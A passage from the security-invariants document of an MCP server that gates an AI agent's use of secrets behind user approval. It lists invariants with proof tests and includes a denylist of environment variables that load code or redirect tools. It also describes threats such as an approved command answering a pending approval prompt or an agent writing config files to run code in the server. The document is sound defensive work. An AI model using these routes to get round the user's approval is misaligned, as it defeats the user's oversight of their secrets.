  instruction. What is left is that `■ END` is missing, which tells only a user
  who knows to look for it.
- **A long request in Claude Code.** Its dialog shows the first three lines of
  the message. In normal mode it shows the note in full, or only the end of it
  in a window that is too low. In fullscreen mode it shows one row of the note,
  so the request cannot be read in the dialog at all: the user has the three
  lines, and `ctrl+o` when they offer it.
- **The transcript.** Nothing in it is proof, the signs `■` and `▸` included: it
  shows what the agent sent and what commands printed, and either can hold any
  character. It has the command and the names of the secrets, but not the
  stores, expiries, references, passed-through variables, or a working directory
  or timeout the agent left out. It shows a control character as an escape
  (`\u001b`, `\r`) and a direction override as a replacement character. A
  zero-width character vanishes, and a no-break space or a look-alike letter
  looks ordinary. When the agent made several calls at once it lists them all,
  so it may not tell which one the open dialog belongs to.
- **The explanations.** A client can cut them off without a sign, the
  local-store sentence included. Claude Code never shows those of a long
  request, and in fullscreen mode only the first 50 or so characters of a short
  one's note: the check that both ends are visible. In a window under 74
  columns (78 for an overwrite) it cuts that sentence too: down to 51 columns
  "Decline unless you see" is left, below that not even all of these words.

**Proof:** unit: the layout in both forms, at every limit, and against an
emulation of Claude Code's dialog (`test/support/claude-dialog.ts`) and of a
client that wraps and crops, for all three prompts, with hostile text as
properties (`src/approval/layout.test.ts`); the texts and the quoting, with a
round-trip property, and the sample in the user documentation compared with
the renderer (`src/approval/prompt.test.ts`,
`src/approval/linkPrompt.test.ts`); the limits
(`src/approval/request.test.ts`, `src/approval/Approval.test.ts`) and the run
handler (`src/mcp/run.test.ts`); e2e, where the prompt is parsed back
independently in both forms (`test/support/e2e/prompt.ts`) and
compared with the argv the child received (`test/e2e/run-prompt.test.ts`),
and the store, expiry and local-store sentence in the prompt
(`test/e2e/local-store.test.ts`);
redteam-mcp (`test/redteam/mcp/prompt.redteam.test.ts`,
`test/redteam/mcp/elicitation.redteam.test.ts`,
`test/redteam/mcp/storage.redteam.test.ts`, and the independent
reviewer's `test/redteam/mcp/links.redteam.test.ts`); redteam-process, where
an approved command reads the store and the prompt is checked for the
sentence (`test/redteam/process/localstore.redteam.test.ts`).

#### C4 — What is approved is what runs

The request is frozen before the prompt and the same object is executed.

- Whether each bound field is a link, and its reference, are frozen with the
  request. If either differs when it is resolved, the run fails and nothing
  runs.
- The store of each bound secret, and its revision there, are frozen with the
  request. `resolve` reads only from that store and never consults the other
  one, so a secret of the same name saved in the other store after the prompt
  cannot take its place. A different revision (the secret was changed or
  replaced while the prompt was open) fails with `SecretChanged`, an entry
  that expired before it is resolved with `SecretExpired`, and nothing runs. A
  secret already expired when the request is frozen refuses the run before
  anyone is asked.
- In 1Password the revision is the item's ID and its `version`, which every
  change raises (the ID alone, should `op` give no version). The item is read
  by that ID, and what `op` then returns must be that item at that version,
  with the name, vault and link state of the listing. An item deleted since is
  not found, whatever now has its name.
- A bound link is checked against a listing before anything is read. The
  prompt shows its reference, not the version of the item it points to: a
  target changed before the listing after approval is read as it then is.

**Proof:** unit (`src/approval/request.test.ts`, `src/mcp/run.test.ts`, with
`TestClock` for expiry, `src/provider/Registry.test.ts`,
`src/provider/local/LocalStore.test.ts`,
`src/provider/onepassword/OnePassword.test.ts`, `src/guard/Exclusive.test.ts`,
the provider contract `test/support/provider-contract.ts`); integration on
Bun (`src/provider/local/LocalStore.bun.test.ts`); e2e, with the
link changed in the fake `op` while the prompt is open
(`test/e2e/run-approval.test.ts`), and with a local entry overwritten or
expiring while the prompt is open (`test/e2e/run-prompt.test.ts`,
`test/e2e/local-store.test.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/prompt.redteam.test.ts`,
`test/redteam/mcp/elicitation.redteam.test.ts`,
`test/redteam/mcp/storage.redteam.test.ts`).

#### C5 — Every run prompts

There is no approval caching in v1. An approval that is sent a second time
runs nothing (C7).

**Proof:** e2e (`test/e2e/run-approval.test.ts`); unit
(`src/approval/Approval.test.ts`); redteam-mcp
(`test/redteam/mcp/elicitation.redteam.test.ts`,
`test/redteam/mcp/requeststate.redteam.test.ts`).

#### C6 — No approval prompt is open while an approved command runs

In one server, at most one approval prompt is open at a time (a run, an
overwrite I6, a link L1), and none while an approved command runs: not before
the command and everything it started are gone (X5) and its output is
collected. An approved command runs as the user, so it could write an answer
where the client writes. Whatever it writes must find no prompt to answer.

- One gate per server. Whoever asks holds it from before the prompt is
  rendered until the answer; `run` holds it until the command is gone. What
  the prompt shows is read while holding it, so it is current when shown.
- Waiting for the gate is first come, first served and bounded (35 s). Then
  the request ends with fixed text and nobody was asked. A cancelled call
  leaves the queue. Success, failure and cancellation all release the gate.
- A tool call has 45 s (`CALL_BUDGET_SECONDS`) until it asks the user or is
  refused, all its waits together: for the gate, for the lock (X6) and for a
  store to answer (S6). Common clients drop a call after 60 s without a word
  to the user or the agent, and in MCP 2026-07-28 a prompt that comes later
  belongs to nobody. The time the user takes is not counted; the 45 s start
  again with the answer, for what is left to do before the command starts.
  What has begun to change something is not cut short by this: a write to a
  store and an approved command have their own limits. What a store reads
  before it writes is.
- One exception, in MCP 2026-07-28. While a prompt is open there no call is in
  flight, so the server cannot tell a user who is still reading from a client
  that gave the call up, and the prompt would keep everyone waiting for its
  whole time limit. A request that has waited its whole 35 s then takes the
  prompt back, if the user has had it for at least 30 s, and is asked about
  next. The prompt taken back ends as not approved, before the next one opens,
  and an answer to it finds nothing (C7). A younger prompt stays, and so does
  one whose call is in flight, as with every older revision; while a command
  runs there is no prompt to take back. The waiting request then ends as
  above. This is for prompts only: the link to a form (I5) holds nobody up, so
  one that a client gave up on stays until the form's time is over.
- If something an earlier command started could not be killed (X5), nobody is
  asked until it is gone.
- The ids of the server's requests are 48 random bits, and the handles that
  take their place in MCP 2026-07-28 are 256 (C7). An answer the command
  wrote before it ended, but which the server reads only after the next
  prompt opened, would have to name an id nobody could know yet.
- The gate is the server's, not the session's or the revision's: a client that
  mixes revisions on one connection has one prompt open at most.
- The gate is always taken before the per-user lock (X6), never after it.
- The dialog that offers the localhost form's link (I5) is not an approval and
  does not wait: accepting it stores and approves nothing.
- What remains is under
  [What this does not protect](#what-this-does-not-protect): other programs of
  the same user, and what a command starts beyond the server's reach.

**Proof:** e2e (`test/e2e/approval-gate.test.ts`: an approved command, and a
process it leaves behind, write accepts for a second pending `run` through the
client's end of the pipe, and the second command does not run (Linux only, it
needs `/proc`); neither an overwrite nor a link prompt opens while a command
runs, and the overwrite prompt then says what the item holds by then; guessed
ids approve nothing, nor can a client of MCP 2025-06-18 guess them); unit,
with `TestClock`
(`src/approval/Approval.test.ts`: order, bound, taking a prompt back,
cancellation, release on every way out; `src/domain/callBudget.test.ts`, and
`src/mcp/waits.test.ts`, the whole server's waits with the official clients
and their own time limit; `src/mcp/bridge.test.ts`;
`src/guard/Exclusive.test.ts`; `src/cli/layers.test.ts`, that the
server's approval asks its guard for leftovers; `src/mcp/requestIds.test.ts`,
`src/mcp/run.test.ts`, `src/mcp/intake/link.test.ts`,
`src/intake/IntakeSessions.test.ts`); redteam-mcp
(`test/redteam/mcp/elicitation.redteam.test.ts`, and
`test/redteam/mcp/requeststate.redteam.test.ts`, where a request takes an
abandoned prompt's place and one connection mixes revisions).

#### C7 — An answer counts once, and only for the question and the call it belongs to

In MCP 2026-07-28 the server has no requests of its own. A call that needs the
user's answer ends with the question and an opaque `requestState`, and the
client sends the same call again with the answer and that `requestState`. What
was asked stays in the server; from the second call it takes only the answer.

- `requestState` is a handle: 256 random bits, new for every question, with no
  data in it. The server keeps its SHA-256 and compares in constant time. The
  handle is in the result that carries the question and nowhere else: not in
  its text, not in an error, not in a log line at any level.
- The first request that names a handle spends it, whatever else that request
  says: also one whose answer is malformed, that names a tool there is not, or
  that is for another method. A handle that is spent, unknown, or from a
  question that has ended gets one fixed text. Nothing runs and nobody is
  asked.
- A request that is refused before its content is read spends nothing: its
  metadata is missing or malformed, or names a revision there is not, or its
  method does not exist. Effect answers it before the server's code sees it. It
  runs nothing and answers nothing, and the question stays as open as it was.
  That gives nobody anything: only the client was given the handle, it can
  still answer once at most, and what then runs is still what was shown.
- The call must be the same one: the same tool with the same arguments (the
  order of an object's keys does not matter). Otherwise what waited for the
  answer is stopped, and nothing runs. A handle is never good for another
  call's question.
- What runs, is stored or is linked is what was frozen when the question was
  asked (C4), never anything read from the second call.
- An answer without a handle is ignored, and the user is asked. An answer to
  some other question counts as none: ours is asked again under a new handle,
  within the same time limit.
- A question ends with its time limit (C1; for the link to a form, the form's),
  when it is taken back (C6), and with the server. No handle outlives the
  process: an answer that comes after a restart gets the fixed text above, and
  the user is asked only if the agent calls the tool again.
- Cancelling the call in flight, the first or a later one, stops the work,
  kills a running command (X5) and releases the gate. The server's end does so
  for work that no call waits for too. A cancellation of a call that has
  already ended with a question changes nothing, as MCP has it; the question
  then ends in one of the ways above.
- What the client can show comes with every call. A question is asked only if
  the call in flight says that the client can show it; otherwise the answer
  is as for a client that never could (C1).
- At most 16 questions are open. Past that a request ends with fixed text and
  nobody is asked.
- The two ways of asking do not mix. A handle answers nothing in an older
  revision, where a call has no place for one, and an answer to a request of
  the server answers no handle.

**Proof:** unit, with `TestClock` (`src/mcp/bridge.test.ts`,
`src/mcp/digest.test.ts`); redteam-mcp over raw stdio, as a hostile client
(`test/redteam/mcp/requeststate.redteam.test.ts`); e2e and redteam-mcp as a
whole a second time with a client of that revision, and so the files of
redteam-process that drive a server (shutdown, the lock, what a command can
reach). After each of these tests the harness checks every question's members,
its handle's form, that the handle is nowhere else in what the server wrote
(`questionProblems` in `test/support/e2e/harness.ts`), and that the client did
speak the revision (`revisionProblems`).

### Execution

#### X1 — No shell

Commands are argv arrays spawned without a shell. The server never builds a
shell string.

**Proof:** unit (`src/runner/Runner.test.ts`); e2e with shell metacharacters
in the arguments and the executable (`test/e2e/run-execution.test.ts`).

#### X2 — Secrets reach the child only through its environment

Secrets reach the child only through environment variables. The child inherits
no file descriptors beyond stdin (`/dev/null`), stdout and stderr.

**Proof:** unit (`src/runner/Runner.test.ts`); e2e
(`test/e2e/process-stdout-and-flags.test.ts`); redteam-core
(`test/redteam/core/runner.redteam.test.ts`,
`test/redteam/core/domain.redteam.test.ts`); redteam-process
(`test/redteam/process/process.redteam.test.ts`).

#### X3 — The provider's variables never reach the child

No 1Password variable reaches the child's environment, and the child cannot
read one from the server (X6).

- The whole `OP_` prefix is reserved, not only the credentials
  (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_SESSION`, `OP_SESSION_*`, `OP_CONNECT_*`):
  every `OP_*` variable is stripped from the child's environment, refused as a
  `run` target, and refused in `SECRETS_PASS_ENV` (the server then refuses to
  start). The list lives in `src/provider/onepassword/env.ts`.
- A provider may declare further names or `PREFIX_*` patterns of its own; they
  are treated the same way.
- This holds whether or not 1Password is enabled: the `OP_` prefix stays
  reserved with only the local store, so a stray 1Password token in the
  client's environment never reaches a child.

**Proof:** unit (`src/provider/onepassword/env.test.ts`,
`src/provider/Registry.test.ts`,
`src/provider/onepassword/OnePassword.test.ts`, `src/domain/env.test.ts`,
`src/domain/passEnv.test.ts`, `src/cli/config.test.ts`,
`src/approval/request.test.ts`, `src/runner/Runner.test.ts`); e2e
(`test/e2e/run-execution.test.ts`, `test/e2e/process-hardening.test.ts`,
`test/e2e/process-lock-and-sweep.test.ts`); redteam-mcp, with only the local
store enabled (`test/redteam/mcp/storage.redteam.test.ts`); redteam-process
(`test/redteam/process/process.redteam.test.ts`,
`test/redteam/process/localstore.redteam.test.ts`).

#### X4 — Environment variable names are checked

Env var names must match `^[A-Za-z_][A-Za-z0-9_]*$`, be at most 128
characters, be unique ignoring case, and not be refused by the denylist below
or the provider's own (X3).

**Proof:** unit (what must be refused, written out by what a program does with
the value, `src/domain/envDenylist.test.ts`; what must be allowed,
`src/domain/names.test.ts`; `src/domain/env.test.ts`,
`src/runner/Runner.test.ts`); redteam-core
(`test/redteam/core/domain.redteam.test.ts`,
`test/redteam/core/runner.redteam.test.ts`).

The denylist is compared on the upper-cased name. Its authoritative home is
`src/domain/envDenylist.ts` with its tests (`envDenylist.test.ts`,
`names.test.ts`):

1. **Exact names** that shells, loaders, interpreters and common tools read as
   code, paths or endpoints: `PATH`, `HOME`, `IFS`, `ENV`, `BASH_ENV`,
   `NODE_OPTIONS`, `NODE_V8_COVERAGE`, `CLASSPATH`, `EDITOR`, `PAGER`,
   `HTTP_PROXY`, `SSL_CERT_FILE`, `KUBECONFIG`, `__PROTO__` and about a
   hundred more.
2. **Prefixes** for loader and interpreter families: `LD_`, `DYLD_`, `PYTHON`,
   `PERL`, `RUBY`, `GIT_`, `MALLOC_`, `GLIBC_`, `BASH_`, `LUA_`, `ERL_`,
   `JAVA`, `_JAVA_`, `JDK_`, `RUST`, `CGO_`, `DOTNET_`, `COMPLUS_`,
   `CORECLR_`, `ASPNETCORE_`, `OPENSSL_`, `KRB5`, `XDG_`, `DBUS_`, `SOCKS`,
   `LESS`, `ELECTRON_`.
3. **Suffixes** that mark the value as a path, option string, hook, script,
   endpoint, history file or program: `PATH`, `DIR`, `DIRS`, `HOME`, `FILE`,
   `FILES`, `CONFIG`, `CONF`, `RC`, `INIT`, `STARTUP`, `HISTORY`, `OPTIONS`,
   `OPTS`, `FLAGS`, `ARGS`, `HOOK`, `HOOKS`, `PROXY`, `REGISTRY`,
   `INDEX_URL`, `BUNDLE`, `LIBRARY`, `LIBS`, `MODULES`, `SOCK`, `EDITOR`,
   `PAGER`, `ASKPASS`, `SHELL`.
4. **Tool configuration prefixes**, refused unless the name ends with a
   credential suffix (`_TOKEN`, `_TOKENS`, `_PASSWORD`, `_PASSWD`, `_SECRET`,
   `_KEY`, `_AUTH`, `_USER`, `_USERNAME`): `NPM_CONFIG_`, `YARN_`, `BUN_`,
   `DENO_`, `PIP_`, `UV_`, `DOCKER_`, `CARGO_`, `MAVEN_`, `GRADLE_`,
   `COMPOSER_`, `GEM_`, `SSH_`. So `DOCKER_PASSWORD` and
   `CARGO_REGISTRY_TOKEN` work, while `DOCKER_HOST` and `PIP_INDEX_URL` do
   not.

Rules 2 to 4 refuse whole families, harmless names included, so the refusal
says which prefix or suffix it is (an entry of the table, never the name) and
how to choose another name. Seven exact names are allowed although a family
would catch them. For `GIT_TOKEN`, `GIT_USERNAME`, `GIT_PASSWORD`,
`RUBYGEMS_API_KEY` and `MAVEN_GPG_PASSPHRASE` the sources of the family's
programs show that none of them reads the name as anything but that
credential; `SLACK_WEBHOOK` and `DISCORD_WEBHOOK` hold a URL. A name joins the
list only with such evidence.

Names whose value is a URL or host stay allowed (`DATABASE_URL`, `DB_HOST`),
because people store exactly those. Only names of environment variables are
refused: a secret may be called `SLACK_HOOK` or `PATH`, and the variable it
is bound to is named separately.

#### X5 — Timeouts, output caps, and nothing left behind

`run` enforces a timeout (default 120 s, maximum 1800 s) and an output cap
(16 KiB per stream after masking), and kills everything the command started.

- The child leads its own process group. On timeout, on cancellation and after
  the command exits, the whole group gets SIGTERM, and SIGKILL after a grace
  period of 2 seconds.
- When the server itself ends (its stdin closes or cannot be read any more, or
  it gets any terminating signal that can be caught), the group gets SIGTERM at once and SIGKILL 200 ms
  later, whatever else the server still does: a client that quits may kill its
  servers a few hundred milliseconds after the first signal. Further signals
  change nothing in that. Nothing new is started from then on, and on Linux
  everything that left the group is killed together with it.
- Not covered: a server that is itself killed with SIGKILL, by a client that
  does not ask first or before those 200 ms are over. On an overloaded machine
  they last longer, up to half a second in our measurements, and what left the
  group up to a second. Nothing is left then to
  stop the command, on Linux and on macOS alike: it runs on with its secrets
  and without its timeout until it ends by itself, and the per-user lock is
  free (X6). Linux can signal a child when its parent dies
  (`PR_SET_PDEATHSIG`), but Bun cannot set that for what it starts, and it
  would not reach what the command has started
  ([design.md 3.4](design.md#34-shutdown-and-signals)).
- On Linux the server is a child subreaper: before and after every provider
  call and every run it kills and reaps every descendant, including processes
  that left the group (`setsid`, double fork, daemons). It is done only when
  the kernel says that the server has no child left, dead ones included, never
  because a look through `/proc` found none: neither a process whose parent is
  killed but slow to die, nor one that forks and exits again and again, nor
  one that is hidden gets past it. If one cannot be killed, or is killed but
  does not die, nothing more runs until it is gone.
- When something still ran after the command had ended, the result says that it
  was stopped, in fixed text: never which, since the names and arguments of
  processes are not the agent's to know. On macOS only the process group is
  looked at.

**Proof:** unit on Node (`src/runner/Runner.test.ts`,
`src/guard/Exclusive.test.ts`); integration on Bun
(`src/runner/Runner.bun.test.ts`, `src/process/reaper.bun.test.ts`,
`src/cli/spawner.bun.test.ts`); e2e
(`test/e2e/run-execution.test.ts`, `test/e2e/process-shutdown.test.ts`,
`test/e2e/process-lock-and-sweep.test.ts`); redteam-core
(`test/redteam/core/runner.redteam.test.ts`); redteam-process
(`test/redteam/process/process.redteam.test.ts`).

#### X6 — The server is closed to its children and other processes of the user

Before serving any request the server scrubs its provider credentials from its
original environment and, on Linux, makes itself non-dumpable, so processes of
the same user cannot read its environment, memory or file descriptors, or
attach a debugger.

- Every `OP_*` value in the original environment block is overwritten in
  place. On macOS, `ptrace(PT_DENY_ATTACH)` is set as well (best effort).
- Children, including `op` itself, are not covered by that protection. So no
  provider call overlaps a running command and no two commands run at once, in
  this server or in any other `secrets` server of the same user: one per-user
  lock (`flock` on a private per-user directory, the runtime directory where
  there is one), released by the kernel when the holder dies.
- That directory can be replaced while a server runs: the system removes the
  runtime directory when the user logs out, and makes a new one at the next
  login. So a server takes the lock where a server started at that moment would
  take it, chosen and checked anew each time and once more when it has the lock,
  and also at every place it has used before. While an operation runs, the
  server looks every 50 ms whether its lock still is the one that counts. It
  takes the new one too; if another process already has that, the operation is
  stopped and swept, and the request fails with fixed text. With no directory
  to lock, or no file descriptor to look with, nothing is started.
- Waiting for the lock is bounded (45 s, also when the system's clock is set
  back; in a tool call, by what is left of its 45 s if that is less, C6) and
  ends when the request is cancelled; when the time is up the
  request fails with fixed text that says whether this server or another
  process of the user holds it.
- The lock also orders every local-store write, delete and sweep, and the
  `secrets add`, `list` and `remove` commands. The store is inside the lock's
  directory (T1), so servers that share a store share the lock. Servers that
  chose different lock directories also use different stores (see
  [Known gaps](#known-gaps-in-the-proof)).
- `op` leaves a background process (`op daemon`), whatever `OP_CACHE` says,
  that keeps the environment `op` was given, a service-account token included.
  On Linux it is killed with everything else that a call leaves (X5), before
  anything the user approves can run.
- The server refuses to start when 1Password credentials are present and the
  scrub failed, and on Linux when it could not make itself non-dumpable or a
  child subreaper.

**Proof:** e2e on source and binary, with a probe that tries each route
(`test/e2e/process-hardening.test.ts`) and its negative control
(`test/e2e/process-probe-control.test.ts`), two-server tests
(`test/e2e/process-lock-and-sweep.test.ts`, also with the directory replaced
between their starts), a store while a run executes
(`test/e2e/intake.test.ts`), the commands waiting for the lock
(`test/e2e/cli.test.ts`), and `secrets add` and a running server sharing
one store (`test/e2e/local-store.test.ts`); unit (`src/process/harden.test.ts`;
`src/guard/Exclusive.test.ts`, which also covers every call a store takes,
two stores sharing one lock and a lock that cannot be used;
`src/cli/layers.test.ts`, the store inside the lock directory;
`src/layering.test.ts`); integration on Bun (the scrub,
`src/process/harden.bun.test.ts`; `src/process/userLock.bun.test.ts`,
`src/process/reaper.bun.test.ts`); redteam-process
(`test/redteam/process/process.redteam.test.ts`; the store following the
lock directory, `test/redteam/process/localstore.redteam.test.ts`).

#### X7 — Approved commands get a minimal environment

An approved command runs in a minimal environment. Nothing else of the
server's environment reaches the child.

- It gets: the secrets bound in that request; `PATH`, `HOME`, `USER`,
  `LOGNAME`, `SHELL`, `LANG`, `LANGUAGE`, the `LC_` categories by exact name,
  `TZ`, `TERM` and `TMPDIR` when set; and the exact names the user lists in
  `SECRETS_PASS_ENV`.
- `SECRETS_PASS_ENV` is server configuration, never the agent's. An invalid
  name or any `OP_*` name refuses to start.
- The prompt names every passed-through variable and says its value is not
  masked. It says that there is no shell and that the environment is minimal:
  a long prompt lists the variables, a short one gives `PATH` and `HOME` as
  examples, and the user documentation has the list.
- Variables the OS or the child's own runtime adds after exec (macOS's
  `__CF_USER_TEXT_ENCODING`; a shell's `PWD`, `SHLVL`, `_`) do not come from
  the server and are not part of this list.
- A minimal environment is not a sandbox: the command still runs as the user.

**Proof:** unit, on the runner under Node (`src/runner/Runner.test.ts`,
`src/domain/env.test.ts`, `src/domain/passEnv.test.ts`,
`src/approval/prompt.test.ts`, `src/mcp/run.test.ts`,
`src/cli/config.test.ts`); integration on Bun
(`src/runner/Runner.bun.test.ts`, through the shared runner scenarios); e2e on
source and binary (`test/e2e/run-execution.test.ts`); redteam-mcp
(`test/redteam/mcp/prompt.redteam.test.ts`); redteam-process
(`test/redteam/process/process.redteam.test.ts`).

#### X8 — No debugger or foreign code through Bun's runtime variables

The server refuses to start (fixed text, exit 78) when a Bun runtime variable
that opens a debugger, loads code or changes module resolution is set to a
non-empty value: `BUN_OPTIONS`, `BUN_INSPECT*`, `BUN_JSC_*`,
`BUN_RUNTIME_TRANSPILER_CACHE_PATH`, `NODE_PATH`.

- A debugger would be listening before any of our code runs, so refusing is
  the only defence.
- What the refusal guarantees is that the server then serves nothing. A
  `BUN_OPTIONS` preload has already run by then; nothing in our code can stop
  it.
- An empty value is allowed, so a client configuration can clear an inherited
  one.

**Proof:** unit (`src/process/runtimeEnv.test.ts`); e2e on source and binary
(`test/e2e/process-hardening.test.ts`; the store commands,
`test/e2e/cli.test.ts`); redteam-process
(`test/redteam/process/process.redteam.test.ts`).

### Scope and input

#### P1 — Scope per store: the configured vault, allowed link vaults, the store directory

The agent cannot choose where a provider call goes.

- 1Password: every provider call names one vault chosen by the server: the
  configured vault, or the vault a link points to (L4). A link's vault is
  touched only to check a link the user has just approved (metadata only)
  and to resolve an approved run (C2). The agent cannot name a vault, and no
  link reaches a vault missing from `SECRETS_LINK_VAULTS`.
- An item is in that vault if the vault `op` reports for it has the configured
  ID or, ignoring case, name. An item that is read, and whose vault `op`
  reports without a name, is in it if the vault has the ID the listing gave. A
  listing with an item of any other vault is refused whole: it is never taken
  for an empty vault, in which a store would put a second item of the same
  name (P5).
- Local store: every file operation is inside the one store directory the
  server chose (T1). The only agent-derived part of a path is a validated
  secret name (P2), hex-encoded (T5).

**Proof:** unit, on the fake `op`'s call log
(`src/provider/onepassword/OnePassword.test.ts`); e2e, on the fake `op`'s
call log at the prompt and after the run (`test/e2e/mcp.test.ts`,
`test/e2e/run-approval.test.ts`); redteam-core
(`test/redteam/core/provider.redteam.test.ts`, and for links the independent
reviewer's `test/redteam/core/links.redteam.test.ts`); for the local store,
unit (`src/provider/local/LocalStore.test.ts`, through its T1 and T5 tests:
no test there is titled P1) and redteam-core
(`test/redteam/core/localstore.redteam.test.ts`, forged names and file names
that decode to path parts).

#### P2 — Names are validated before the provider

Secret names match `^[A-Za-z][A-Za-z0-9_-]{0,63}$`; field names match
`^[a-z][a-z0-9_]{0,31}$`. Anything else is rejected before reaching the
provider.

**Proof:** unit and property (`src/domain/names.test.ts`,
`src/mcp/intake/args.test.ts`, `src/approval/request.test.ts`, and the
provider contract `test/support/provider-contract.ts`; on the command line,
`src/cli/commands/add.test.ts`); e2e
(`test/e2e/intake.test.ts`); redteam-core
(`test/redteam/core/domain.redteam.test.ts`,
`test/redteam/core/localstore.redteam.test.ts`).

#### P3 — Agent strings are never provider CLI flags

Agent strings and user-typed references are never parsed as provider CLI
flags: they are validated, and passed after `--` or as flag values.
References are parsed against a strict grammar (L3), and only their vault part
reaches argv, as a flag value. A field is looked up in what `op` returned, so
its name reaches argv only in the tags a store writes. Positionals remain IDs
from the provider's own output.

**Proof:** unit (`src/provider/onepassword/OnePassword.test.ts` and the
provider contract); redteam-core with a hostile `op`
(`test/redteam/core/provider.redteam.test.ts`, and for links the independent
reviewer's `test/redteam/core/links.redteam.test.ts`).

#### P4 — No in-memory provider in a shipped binary

The in-memory provider cannot be selected in a shipped binary.
`SECRETS_PROVIDERS` accepts only `local` and `onepassword`; anything else
refuses to start (fixed text, exit 78).

**Proof:** e2e (`test/e2e/shipped-artifact.test.ts`, `test/e2e/mcp.test.ts`,
`test/e2e/cli.test.ts`, `test/e2e/local-store.test.ts`); unit
(`src/cli/config.test.ts`, `src/domain/providerSettings.test.ts`,
`src/domain/storage.test.ts`, `src/provider/Registry.test.ts`); redteam-core,
a store that is not enabled refused by the registry
(`test/redteam/core/localstore.redteam.test.ts`); redteam-mcp, no `op` with
only the local store (`test/redteam/mcp/storage.redteam.test.ts`);
redteam-process (`test/redteam/process/startup.redteam.test.ts`,
`test/redteam/process/localstore.redteam.test.ts`).

#### P5 — Duplicates fail closed, across stores too

Two stored items with the same name fail closed: a run or a store reports the
ambiguity and never picks one.

- In 1Password this is decided when the vault is listed: the name is listed
  once, with `ambiguous: true`, and every run binding it, and every
  `secret_request` for it, is refused before anyone is asked. An item that
  gets the name after the listing changes nothing, since the approval is bound
  to an item (C4).
- Two non-empty fields with the same label in one item fail the same way when
  that field is resolved.
- Two items matching a link's target, or two fields matching its field, fail
  the same way.
- A name held by two stores (compared ignoring ASCII case) is listed in both
  with `ambiguous: true`, and refused in the same way.
- Saving a name that another store holds (ignoring ASCII case) is refused
  (`exists`), never moved.
- While an enabled store cannot be listed, nobody can tell whether it holds
  the same name. So every run that binds a secret is refused before the
  prompt, from whichever store, and nothing new is saved in another store.
  The refusal is fixed text that names the store, says why this stops the
  call and what the user can do. `secret_submit` alone does not name it: it
  answers `unavailable`, as for every store failure.
- `secrets_list` and `secrets list` show what the stores that answered hold
  and name each store that did not; when none answered they show the errors
  only. Nothing is decided on such a partial listing: the registry gives it a
  type of its own (`Listing`), and a run or a save asks for the complete one,
  which fails instead. A local store that is not private at start still
  refuses the start as a whole (T1).
- Within the local store, names are unique ignoring ASCII case.
- Within 1Password, names are matched exactly.

**Proof:** unit (`src/provider/onepassword/OnePassword.test.ts`,
`src/provider/Registry.test.ts`, `src/mcp/run.test.ts`,
`src/mcp/tools.test.ts`, `src/provider/local/LocalStore.test.ts`,
`src/cli/commands/add.test.ts`, `src/cli/commands/list.test.ts`,
`src/cli/layers.test.ts`, `src/ui/IntakeForm.test.ts`);
integration on Bun (`src/provider/local/LocalStore.bun.test.ts`); e2e
(`test/e2e/run-prompt.test.ts`, `test/e2e/cli.test.ts`,
`test/e2e/local-store.test.ts`); redteam-core with a hostile `op`
(`test/redteam/core/provider.redteam.test.ts`, and for links the independent
reviewer's `test/redteam/core/links.redteam.test.ts`), and case twins in and
across stores (`test/redteam/core/localstore.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/storage.redteam.test.ts`).

#### P6 — Configuration only from the environment and arguments

The binary takes configuration only from its environment and arguments.

- It does not load `.env*`, `bunfig.toml` (in its working directory, its home
  or `$XDG_CONFIG_HOME`), `tsconfig.json`, `package.json` or `node_modules/`
  from its working directory, which an agent with file access could write to
  switch the vault or run code inside the server before hardening.
- This holds for the compiled binary. The source entrypoint
  (`bun src/bin.ts`) reads these files by design.
- The stores are server configuration, never the agent's:
  `SECRETS_PROVIDERS` (default `local`; a comma list of `local` and
  `onepassword`, non-empty, without repeats), `SECRETS_DEFAULT_PROVIDER`
  (default `local` when enabled, else the only store; must be enabled) and
  `SECRETS_LOCAL_TTL_SECONDS` (the lifetime the form selects by default;
  default 24 hours, clamped to 60 seconds to 7 days). An invalid value
  refuses to start (fixed text, exit 78).
- A numeric setting (`SECRETS_LOCAL_TTL_SECONDS`,
  `SECRETS_APPROVAL_TIMEOUT_SECONDS`, `SECRETS_INTAKE_TTL_SECONDS`,
  `SECRETS_INTAKE_WAIT_SECONDS`) that is not a whole number refuses to start
  with fixed text that never quotes it (`a SECRETS_ variable in the
  environment has a value of the wrong type`, exit 78). A whole number out
  of range is clamped.
- `SECRETS_VAULT` or `SECRETS_LINK_VAULTS` set while 1Password is not
  enabled refuses to start, so links never silently stop working.
- `OP_CONNECT_HOST` or `OP_CONNECT_TOKEN` set to a non-empty value while
  1Password is enabled refuses to start: with them `op` talks to a Connect
  server, which can neither list nor store items. With the local store alone
  they change nothing. An `OP_*` variable set to nothing counts as not set, and
  `op` does not get it, since it would take two empty ones for a server.
- When `SECRETS_PROVIDERS` is unset (or empty) and `SECRETS_VAULT`,
  `SECRETS_LINK_VAULTS` or any `OP_*` variable is set to a non-empty value
  (the prefix X3 reserves, not only the credentials: `OP_ACCOUNT` counts),
  the server refuses to start rather than put a user who meant 1Password on
  the local store unasked, with exit 78 and the fixed text `secrets keeps
  secrets in a local store by default, and this environment is set up for
  1Password; set SECRETS_PROVIDERS to choose: onepassword, local, or
  local,onepassword`. The store commands share these settings and refuse the
  same way. A user of the desktop-app integration who set none of these
  cannot be told apart and gets the local store
  ([What this does not protect](#what-this-does-not-protect)).
- Every refusal to start for a setting is one line of fixed text on stderr
  (S1).
- The store location is not configurable (T1).

**Proof:** for the variables, unit (`src/cli/config.test.ts`,
`src/domain/providerSettings.test.ts`); e2e, the refusals of the real
server and of the store commands (`test/e2e/mcp.test.ts`,
`test/e2e/local-store.test.ts`, `test/e2e/cli.test.ts`); redteam-process,
every 1Password credential, `OP_ACCOUNT`, invalid store choices and
lifetimes (`test/redteam/process/localstore.redteam.test.ts`). For the files,
only against compiled binaries: the release smoke test
(`scripts/release-smoke.sh`, run on every built binary by the release
workflow; checks `.env` and `bunfig.toml`), and a red-team test that runs only
in binary mode (`test/redteam/process/startup.redteam.test.ts`, under
`bun run test:bin` or `bun run verify`; skipped against the source
entrypoint).

### Intake

The user typing a secret into a form.

#### I1 — Short-lived, single-use, bounded sessions

An intake session has a single-use 256-bit token from a CSPRNG and a short
TTL, and is bound to one secret name and list of field names.

- The TTL defaults to 10 minutes and is at most 30.
- At most 8 sessions are pending per process.
- A failed validation keeps the session; the first successful store, or the
  first valid submit that carries a link, consumes the token; the user's
  Cancel ends it. A session waiting for its link approval counts as pending
